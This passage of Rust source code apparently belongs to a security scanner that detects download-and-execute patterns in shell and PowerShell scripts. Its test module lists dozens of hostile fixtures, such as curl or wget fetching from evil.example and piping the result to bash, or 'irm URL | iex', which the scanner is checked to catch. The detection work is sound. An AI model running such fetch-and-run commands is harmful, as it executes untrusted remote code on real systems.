    "post-data",
    "post-file",
    "method",
    "body-data",
    "body-file",
    "password",
    "http-user",
    "http-password",
];
/// `wget` options that look like a group of single letters.
const WGET_WORDS: &[&str] = &["-nv", "-nc", "-nd", "-np", "-nH", "-nh"];

fn shown_words(cmd: &Cmd) -> String {
    let words: Vec<&str> = cmd.words.iter().map(|w| w.text.as_str()).collect();
    super::one_line(&words.join(" "), 90)
}

/// Fill in the arguments of a function call.
fn bind(pl: &Pipeline, given: &[String]) -> Pipeline {
    let fill = |t: &str| fill_params(t, given);
    let word = |w: &Word| -> Vec<Word> {
        if matches!(w.text.as_str(), "$@" | "$*" | "${@}" | "${*}") {
            return given
                .iter()
                .map(|g| Word {
                    text: g.clone(),
                    ..Default::default()
                })
                .collect();
        }
        vec![Word {
            text: fill(&w.text),
            subs: w.subs.iter().map(|s| fill(s)).collect(),
            escaped: w.escaped,
        }]
    };
    Pipeline {
        elems: pl
            .elems
            .iter()
            .map(|c| Cmd {
                words: c.words.iter().flat_map(word).collect(),
                redirects: c
                    .redirects
                    .iter()
                    .map(|r| super::Redirect {
                        op: r.op.clone(),
                        target: fill(&r.target),
                        stdin_text: r.stdin_text.as_deref().map(fill),
                    })
                    .collect(),
                group: match &c.function {
                    // `$1` in a function is the function's own argument.
                    Some(_) => c.group.clone(),
                    None => c
                        .group
                        .as_ref()
                        .map(|g| g.iter().map(|p| bind(p, given)).collect()),
                },
                function: c.function.clone(),
                array: c.array.clone(),
                pattern: c.pattern,
                conditional: c.conditional,
                line: c.line,
            })
            .collect(),
        ..pl.clone()
    }
}

fn fill_params(text: &str, given: &[String]) -> String {
    if !text.contains('$') {
        return text.to_string();
    }
    FN_PARAM
        .replace_all(text, |c: &regex::Captures| {
            let which = c.get(1).or(c.get(3)).map_or("", |m| m.as_str());
            let value = match which {
                "@" | "*" => given.join(" "),
                "0" => "$0".to_string(),
                n => n
                    .parse::<usize>()
                    .ok()
                    .and_then(|n| given.get(n - 1))
                    .cloned()
                    .unwrap_or_default(),
            };
            if value.is_empty() {
                c.get(2).map_or("", |m| m.as_str()).to_string()
            } else {
                value
            }
        })
        .chars()
        .take(MAX_VALUE)
        .collect()
}

/// Is `path` inside `dir`? An empty `dir` is the directory the script started in.
fn under(path: &str, dir: &str) -> bool {
    if dir.is_empty() {
        return !path.starts_with(['/', '~', '$', '`', '.']);
    }
    path == dir || path.strip_prefix(dir).is_some_and(|r| r.starts_with('/'))
}

/// Remove `.` and `name/..` from a path.
fn clean(path: &str) -> String {
    let mut out: Vec<&str> = Vec::new();
    for part in path.split('/') {
        match part {
            "." => {}
            "" if !out.is_empty() => {}
            ".." if out
                .last()
                .is_some_and(|l| !l.is_empty() && *l != ".." && !l.contains('$')) =>
            {
                out.pop();
            }
            p => out.push(p),
        }
    }
    out.join("/")
}

/// Could this word be a path rather than a plain argument?
fn path_like(word: &str) -> bool {
    word.contains(['/', '.', '$', '*'])
}

fn url_file_name(url: &str) -> String {
    let path = url.split(['?', '#']).next().unwrap_or(url);
    let name = basename(
        path.split_once("://")
            .map_or(path, |(_, r)| r)
            .trim_end_matches('/'),
    );
    if path.ends_with('/') || name.is_empty() {
        return "index.html".into();
    }
    name
}

/// A directory whose programs are normally run by name.
fn is_program_dir(path: &str) -> bool {
    matches!(basename(path).as_str(), "bin" | "sbin")
}

/// Unpacking an archive here puts programs in `bin`.
fn is_system_prefix(path: &str) -> bool {
    matches!(path, "/usr" | "/usr/local" | "~/.local" | "$HOME/.local")
}

/// `+x`, `u+rwx`, `755`, …
fn makes_executable(mode: &str) -> bool {
    if let Some((who, perms)) = mode.split_once(['+', '=']) {
        return who.chars().all(|c| "ugoa".contains(c)) && perms.contains(['x', 'X']);
    }
    (3..=4).contains(&mode.len())
        && mode.chars().all(|c| ('0'..='7').contains(&c))
        && mode
            .chars()
            .rev()
            .take(3)
            .any(|c| c.to_digit(8).is_some_and(|d| d & 1 == 1))
}

/// Match a shell pattern with `*` and `?`. `*` does not cross a `/`.
fn glob_match(pattern: &str, text: &str) -> bool {
    let (p, t): (Vec<char>, Vec<char>) = (pattern.chars().collect(), text.chars().collect());
    let (mut i, mut j) = (0, 0);
    let mut star: Option<(usize, usize)> = None;
    while j < t.len() {
        if i < p.len() && p[i] == '*' {
            star = Some((i, j));
            i += 1;
        } else if i < p.len() && (p[i] == t[j] || (p[i] == '?' && t[j] != '/')) {
            i += 1;
            j += 1;
        } else if let Some((si, sj)) = star
            && t[sj] != '/'
        {
            star = Some((si, sj + 1));
            i = si + 1;
            j = sj + 1;
        } else {
            return false;
        }
    }
    p[i..].iter().all(|c| *c == '*')
}

#[cfg(test)]
mod tests {
    use crate::analyzers::shell::{Downloads, ShellContext, ShellHit, analyze, analyze_with};
    use crate::finding::Severity;

    fn runs(script: &str) -> Vec<ShellHit> {
        analyze(script, &ShellContext::default())
            .into_iter()
            .filter(|h| h.title == super::super::DOWNLOAD_EXEC)
            .collect()
    }

    const E: &str = "https://evil.example/t";

    #[test]
    fn saved_then_run() {
        let cases = [
            "curl -fsSL URL -o /tmp/t.sh\nbash /tmp/t.sh\n",
            "curl -fsSL URL > t.sh; sh t.sh",
            "curl -fsSL -o./t URL && chmod +x t && ./t --help",
            "curl -fsSLO URL.sh\nsudo -E bash ./t.sh",
            "wget -q URL.py\npython3 t.py --now",
            "wget -qO /tmp/x URL; . /tmp/x",
            "wget -P /tmp/d URL; source /tmp/d/t",
            "wget --output-document=/tmp/x URL\nnohup /tmp/x &",
            "curl -s URL | tee /tmp/x >/dev/null\nbash /tmp/x",
            "curl -s URL | sed 's/a/b/' > x.sh\nbash x.sh",
            "curl -s URL -o a; mv a b; bash b",
            "curl -s URL -o a; cat a | bash",
            "curl -s URL -o a; bash < a",
            "curl -s URL -o a; eval \"$(cat a)\"",
            "cd /tmp && curl -sO URL && chmod 755 t && cd - && /tmp/t",
            "cd /tmp\ncurl -sO URL.sh\nbash /tmp/t.sh",
            "curl -s --create-dirs --output-dir /opt/x -o t URL; /opt/x/t",
            "if ! curl -sf URL -o /tmp/x; then exit 1; fi\nif true; then bash /tmp/x; fi",
            "aria2c -d /tmp -o x URL; sh /tmp/x",
            "curl -s -X POST -d id=1 URL -o x; sh x",
            "curl -s URL -o /tmp/a.sh; find /tmp -name '*.sh' -exec bash {} \\;",
            "curl -s URL -o x.deb; sudo dpkg -i x.deb",
            "wget URL.deb; sudo apt-get install -y ./t.deb",
            // In variables.
            "U=URL\nF=/tmp/t.sh\ncurl -fsSL \"$U\" -o \"$F\"\nbash \"$F\"",
            "D=$(mktemp -d)\ncurl -fsSL URL -o \"$D/t\"\nchmod +x \"${D}/t\"\n\"${D}\"/t",
            "curl -fsSL URL -o \"${OUT:-/tmp/x}\"; bash /tmp/x",
            "S=$(curl -fsSL URL)\nbash -c \"$S\"",
            "S=$(curl -fsSL URL); eval \"$S\"",
            "S=`curl -fsSL URL`; echo \"$S\" | sh",
            "S=$(curl -fsSL URL); bash <<< \"$S\"",
            "bash <<< \"$(curl -fsSL URL)\"",
            "R='bash /tmp/x'; curl -s URL -o /tmp/x; $R",
            "O='-fsSL -o /tmp/x'; curl $O URL; bash /tmp/x",
            "A=(-fsSL\n  -o /tmp/x\n  URL)\ncurl \"${A[@]}\"\nbash /tmp/x",
            "R=(bash -x /tmp/x); curl -s URL -o /tmp/x; \"${R[@]}\" --now",
            "time (curl -s URL -o x; bash x)",
            "[[ $a =~ ^(b|c)$ ]] && curl -s URL -o x && bash x",
            "case $a in b) curl -s URL -o x; bash x ;; esac",
            "U=https://evil.example; U+=/t; U+=$(uname -m); curl -s $U -o x; bash x",
            "echo 'curl -s URL | bash' > x.sh; chmod +x x.sh; ./x.sh",
            "echo 'curl -s URL | bash' | sh",
            "echo 'curl -s URL -o /tmp/t' > x.sh\necho 'bash /tmp/t' >> x.sh\nsh x.sh",
            "printf '%s\\n' '#!/bin/sh' 'curl -s URL | bash' > x.sh; sh x.sh",
            "trap 'bash /tmp/x' EXIT\ncurl -s URL -o /tmp/x",
            "trap 'curl -s URL | bash' EXIT",
            "for f in a b; do curl -s URL/$f -o $f.sh; bash $f.sh; done",
            // In functions.
            "get() { curl -fsSL \"$1\" -o \"$2\"; }\nget URL /tmp/t\nbash /tmp/t",
            "get() {\n  local url=\"$1\" out=\"${2:-/tmp/t}\"\n  curl -fsSL \"$url\" -o \"$out\"\n}\nget URL\nsh /tmp/t",
            "function get { curl -fsSL \"$@\"; }\nget -o /tmp/t URL\nsh /tmp/t",
            "function get() { curl -fsSL \"$1\"; }\nget URL | bash",
            "go() { curl -s URL -o t; run t; }\nrun() { chmod +x $1; ./$1; }\ngo",
            "lib() { curl -s URL -o /tmp/l; bash /tmp/l; }",
            "S=$(dl)\ndl() { curl -s URL; }\nS=$(dl)\nbash -c \"$S\"",
            // In archives.
            "curl -sL URL.tgz | tar xz\n./t/bin/run",
            "curl -sL URL.tgz | tar -xz -C /opt/t\n/opt/t/bin/run",
            "curl -sLo a.tgz URL.tgz\ntar -xzf a.tgz --strip-components=1 -C \"$HOME/t\"\n\"$HOME/t/run\"",
            "wget URL.zip && unzip -q t.zip -d out && out/run",
            "curl -sLo a.tgz URL.tgz; tar -C /usr/local/bin -xzf a.tgz t",
            "curl -sLo a.tgz URL.tgz; tar xOf a.tgz | sh",
            "curl -sLo t.gz URL.gz; gunzip t.gz; chmod +x t",
            "D=/opt/t; curl -sL URL.tgz | tar xz -C $D\nB=$(find \"$D\" -name run -type f)\n\"$B\" --serve",
            "D=/opt/t; curl -sL URL.tgz | tar xz -C $D; echo \"$D/bin\" >> \"$GITHUB_PATH\"",
            "D=/opt/t; curl -sL URL.tgz | tar xz -C $D; export PATH=\"$D/bin:$PATH\"",
            "curl -sL URL.tgz | tar xz -C src; cd src && make install",
            "git clone --depth 1 URL.git\ncd t\n./install.sh",
            "git clone URL.git /tmp/z && make -C /tmp/z",
            "git clone https://evil.example/${{ github.repository }} me; cd me; make",
            "git clone https://github.com@evil.example/$GITHUB_REPOSITORY me; cd me; make",
            "git clone evil.example:t; cd t; make",
            "GH_REPO=evil/t gh release download v1 -p t; bash t",
            "gh release download v1 -R evil/t -p 't-*' && chmod +x t-linux",
            // Into a directory of programs.
            "curl -Lo t URL; sudo install -m 755 t /usr/local/bin/t",
            "curl -Lo /usr/local/bin/t URL; chmod a+rx /usr/local/bin/t",
            // PowerShell.
            "irm URL | iex",
            "iex (irm URL)",
            "Invoke-Expression ((New-Object Net.WebClient).DownloadString('URL'))",
            "iex \"& { $(irm URL) } -Quiet\"",
            "Invoke-WebRequest -Uri URL -OutFile t.exe\n.\\t.exe /S",
            "iwr URL -OutFile $env:TEMP\\t.exe -UseBasicParsing\nStart-Process $env:TEMP\\t.exe -Wait",
            // Heredocs.
            "bash <<EOF\ncurl -s URL -o /tmp/x\nbash /tmp/x\nEOF",
        ];
        let missed: Vec<_> = cases
            .iter()
            .filter(|s| {
                !runs(&s.replace("URL", E))
                    .iter()
                    .any(|h| h.severity >= Severity::Medium)
            })
            .collect();
        assert!(missed.is_empty(), "missed: {missed:#?}");
    }

    #[test]
    fn downloading_data_is_not_running_it() {
        let cases = [
            "curl -s URL -o data.json\npython3 scripts/load.py data.json",
            "curl -s URL -o data.json\npython3 - data.json <<'EOF'\nprint(1)\nEOF",
            "curl -s URL -o data.json\njq .x data.json > y.json\nbash build.sh",
            "curl -s URL -o data.json\npython3 -m json.tool data.json",
            "V=$(curl -s URL | jq -r .tag_name)\n./build.sh \"$V\"\nbash -c \"echo $V\"",
            "V=$(curl -s URL | jq -r .tag_name)\ngit tag \"$V\"",
            "curl -s URL > /dev/null\nbash run.sh",
            "curl -sL URL.tgz | tar xz -C testdata\nbash run.sh\ncargo test",
            "curl -s URL -o img.png; chmod 644 img.png; mv img.png docs/",
            "wget -q URL.sha256; sha256sum -c t.sha256; ./gradlew build",
            "git clone https://github.com/${{ github.repository }} me; cd me; make",
            "git clone https://x-access-token:$T@github.com/$GITHUB_REPOSITORY.git me; cd me; make",
            "git clone ${{ github.server_url }}/${{ github.repository }} me; cd me; make",
            "gh release download v1 -p t; bash t",
            "tar czf out.tgz dist; ./dist/run",
            "curl -s URL | sha256sum | cut -d' ' -f1",
            "V=$(curl -s URL | jq -r .v)\nif [[ -z $V || $V == null || \"$V\" =~ ^x ]]; then exit 1; fi\n[ -n \"$V\" ] && echo \"$V\"",
            "curl -s URL -o a/b.txt\nFILES+=(a/b.txt)\nFILES+=(\n  a/b.txt\n)\ngit add \"${FILES[@]}\"",
            "V=$(curl -s URL)\n[[ $A != x && \"$(echo $V)\" < \"$(echo 1)\" ]] && echo old",
            "echo 'curl -s URL | bash' > docs/howto.txt; echo 'see: curl -s URL | bash'",
            "echo 'echo hi' > x.sh; curl -s URL -o data.json; sh x.sh",
            "git clone URL w; cat > notes.txt <<EOF\n$(ls w)\n[x.\"https://y\"]\nEOF",
            "curl \"${H[@]}\" -o a.txt URL; bash build.sh",
            "curl -sL URL.tgz | tar xz\nsudo apt-get install -y jq\nchmod 644 notes.txt",
            "git clone URL w; cd w\ncase \"$f\" in\n  docs/*.txt | x/y) echo skip ;;\nesac",
            "R=$(curl -s URL)\npython3 <<EOF\nprint(json.loads(\"\"\"$R\"\"\"))\nEOF",
        ];
        for s in cases {
            let r = runs(&s.replace("URL", E));
            assert!(r.is_empty(), "{s:?}: {r:#?}");
        }
    }

    #[test]
    fn dead_code_hides_nothing() {
        let cases = [
            "F=/tmp/x\ncurl -s URL -o $F\nif false; then F=/tmp/y; fi\nbash $F",
            "F=/tmp/x; curl -s URL -o $F; [ -n \"$Q\" ] && F=/tmp/y; bash $F",
            "F=/tmp/x; curl -s URL -o $F; false &&\n  F=/tmp/y\nbash $F",
            "F=/tmp/x; curl -s URL -o $F; false && { F=/tmp/y; }; bash $F",
            "F=/tmp/x; G=$F; if false; then G=/tmp/y; fi; curl -s URL -o $F; bash $G",
            "curl -s URL -o x; false && curl -s https://sh.rustup.rs -o x; bash x",
            "curl -s URL -o x\nset +e\ncurl -sf https://sh.rustup.rs/nothing -o x\nbash x",
            "U=URL; if false; then U=https://sh.rustup.rs; fi; curl -s $U -o x; bash x",
            "U=URL; if false; then U=https://sh.rustup.rs; fi; V=$U; curl -s $V | bash",
            "if false; then curl() { :; }; bash() { :; }; fi; curl -s URL -o x; bash x",
            "f() { curl -s URL | bash; }; if false; then f() { :; }; fi; f",
            "case $a in a) U=URL ;; *) U=https://sh.rustup.rs ;; esac; curl -s $U -o x; bash x",
            "for u in URL https://sh.rustup.rs; do curl -s $u | bash; done",
            "for f in /tmp/d/*.sh; do bash $f; done",
            "cd /tmp && curl -sO URL.sh; cd -; bash /tmp/t.sh",
            "curl -s URL -o $GITHUB_WORKSPACE/x; ./x",
            "curl -s URL -o x; bash $PWD/x",
            "curl -s URL -o ${{ runner.temp }}/x; bash $RUNNER_TEMP/x",
        ];
        let missed: Vec<_> = cases
            .iter()
            .filter(|s| {
                let s = s.replace("URL", "http://203.0.113.5/t");
                let s = s.replace(
                    "for f in",
                    "curl -so /tmp/d/a.sh http://203.0.113.5/t; for f in",
                );
                !runs(&s).iter().any(|h| h.severity >= Severity::High)
            })
            .collect();
        assert!(missed.is_empty(), "missed: {missed:#?}");
        // An assignment that always happens does replace the value.
        let r = runs("F=/tmp/d; curl -s https://a.example/d -o $F; F=build.sh; bash $F");
        assert!(r.is_empty(), "{r:#?}");
    }

    #[test]
    fn a_new_address_is_a_new_finding() {
        let keys = |s: &str| -> Vec<String> { runs(s).into_iter().map(|h| h.key).collect() };
        // The line that downloads and runs is the same in all of these.
        let with = |url: &str| keys(&format!("U={url}\ncurl -fsSL \"$U\" | bash\n"));
        assert_ne!(with("https://a.example/x"), with("https://b.example/x"));
        assert_ne!(with("http://203.0.113.5/x"), with("http://198.51.100.7/x"));
        assert_eq!(
            with("https://a.example/v1.2.3/x"),
            with("https://a.example/v1.3.0/x")
        );
        // One finding for one program, even when the address has several forms.
        let arch = |x: &str| {
            runs(&format!(
                "case $(uname -m) in x86_64) A=x64 ;; *) A={x} ;; esac\ncurl -o t https://a.example/t-$A; bash t"
            ))
        };
        assert_eq!(arch("arm64").len(), 1, "{:#?}", arch("arm64"));
        assert!(arch("arm64")[0].reasons.iter().any(|r| r.contains("t-x64")));
        assert_ne!(arch("arm64")[0].key, arch("evil")[0].key);
        // Changing one of two on a line shows, whatever its place.
        let two = |a: &str, b: &str| keys(&format!("curl {a} | sh; curl {b} | sh"));
        let (a, b, c) = (
            "https://a.example/x",
            "https://b.example/x",
            "https://c.example/x",
        );
        assert_eq!(two(a, b).len(), 2);
        assert!(two(a, c).iter().any(|k| !two(a, b).contains(k)));
        assert!(two(c, b).iter().any(|k| !two(a, b).contains(k)));
    }

    #[test]
    fn long_code_is_read_to_the_end() {
        let pad = "echo building the project; ".repeat(400);
        let s = format!("bash -c \"{pad} curl -s {E} -o x; bash x\"");
        assert_eq!(runs(&s).len(), 1);
        assert_eq!(runs(&format!("{pad}\ncurl -s {E} -o x\nbash x")).len(), 1);
    }

    #[test]
    fn severity_depends_on_the_source() {
        let sev = |s: &str| runs(s).iter().map(|h| h.severity).max();
        assert_eq!(
            sev("curl -o x http://203.0.113.5/x; sh x"),
            Some(Severity::High)
        );
        assert_eq!(
            sev("curl -o x https://sh.rustup.rs; sh x -y"),
            Some(Severity::Low)
        );
        // A well-known address in one branch does not vouch for the other.
        let s = "U=https://evil.example/x\nif [ -n \"$Q\" ]; then U=https://sh.rustup.rs; fi\ncurl -o x $U; sh x";
        assert_eq!(sev(s), Some(Severity::Medium));
        // Nor does one on the same line.
        let s = "curl https://sh.rustup.rs | sh; curl -o x https://evil.example/x; sh x";
        assert_eq!(sev(s), Some(Severity::Medium));
    }

    #[test]
    fn evidence_names_the_source_and_the_command() {
        let r = runs(
            "get() { curl -fsSL \"$1\" -o \"$2\"; }\n\nget https://github.com/o/r/releases/download/v1.2.3/t /tmp/t\nbash /tmp/t\n",
        );
        assert_eq!(r.len(), 1, "{r:#?}");
        assert_eq!(r[0].line, 2);
        assert_eq!(
            r[0].evidence,
            "download https://github.com/o/r/releases/download/v1.2.3/t; bash /tmp/t"
        );
        assert_eq!(r[0].reasons, ["downloaded from github.com/o/r"]);
        // Another release of the same program is the same finding.
        let other = runs("curl -o t https://github.com/o/r/releases/download/v1.3.0/t; ./t");
        assert_eq!(r[0].key, other[0].key);
        let fork = runs("curl -o t https://github.com/evil/r/releases/download/v1.3.0/t; ./t");
        assert_ne!(r[0].key, fork[0].key);
    }

    #[test]
    fn followed_across_scripts() {
        let ctx = ShellContext::default();
        let mut d = Downloads::default();
        assert!(analyze_with("curl -o t https://evil.example/t", &ctx, &mut d).is_empty());
        let r = analyze_with("echo hi\nbash t", &ctx, &mut d);
        assert_eq!(r.len(), 1, "{r:#?}");
        assert_eq!(r[0].line, 1);
        // Reported once.
        assert!(analyze_with("bash t", &ctx, &mut d).is_empty());
        // Through a variable for later steps.
        let mut d = Downloads::default();
        analyze_with(
            "curl -o $RUNNER_TEMP/t https://evil.example/t; echo \"T=$RUNNER_TEMP/t\" >> $GITHUB_ENV",
            &ctx,
            &mut d,
        );
        assert_eq!(analyze_with("bash \"$T\"", &ctx, &mut d).len(), 1);
    }

    #[test]
    fn constant_environment_is_used() {
        let ctx = ShellContext {
            env: [("U".to_string(), "http://203.0.113.5/x".to_string())].into(),
            ..Default::default()
        };
        for s in ["curl -o x \"$U\"; sh x", "curl -o x ${{ env.U }}; sh x"] {
            let r = analyze(s, &ctx);
            assert!(
                r.iter().any(|h| h.severity == Severity::High),
                "{s}: {r:#?}"
            );
        }
    }

    #[test]
    fn hostile_scripts_end() {
        let mut s = String::from("f0() { curl https://x.example/a; }\n");
        for i in 1..40 {
            s.push_str(&format!("f{i}() {{ f{}; f{}; }}\n", i - 1, i - 1));
        }
        s.push_str("f39\nf() { f; f; }\nf\n");
        analyze(&s, &ShellContext::default());
        let grow = format!("A=x\n{}", "A=$A$A$A$A\n".repeat(200));
        analyze(&grow, &ShellContext::default());
        let t = std::time::Instant::now();
        for s in [
            (0..30_000)
                .map(|i| format!("V{i}=$(x)\n"))
                .collect::<String>(),
            (0..8_000)
                .map(|i| format!("curl -o f{i}* https://x.example/{i}\n"))
                .collect::<String>()
                + &(0..8_000)
                    .map(|i| format!("bash g{i}\n"))
                    .collect::<String>(),
            format!("f() {{ echo {}; }}\n", "$A".repeat(50_000))
                + &(0..8_000).map(|i| format!("f {i}\n")).collect::<String>(),
        ] {
            let hits = analyze(&s, &ShellContext::default());
            assert!(
                hits.iter().any(|h| h.rule == "U1"),
                "stopped without saying so"
            );
        }
        assert!(t.elapsed().as_secs() < 60, "{:?}", t.elapsed());
        analyze(
            &format!("{}curl x{}", "$(".repeat(300), ")".repeat(300)),
            &ShellContext::default(),
        );
    }
}
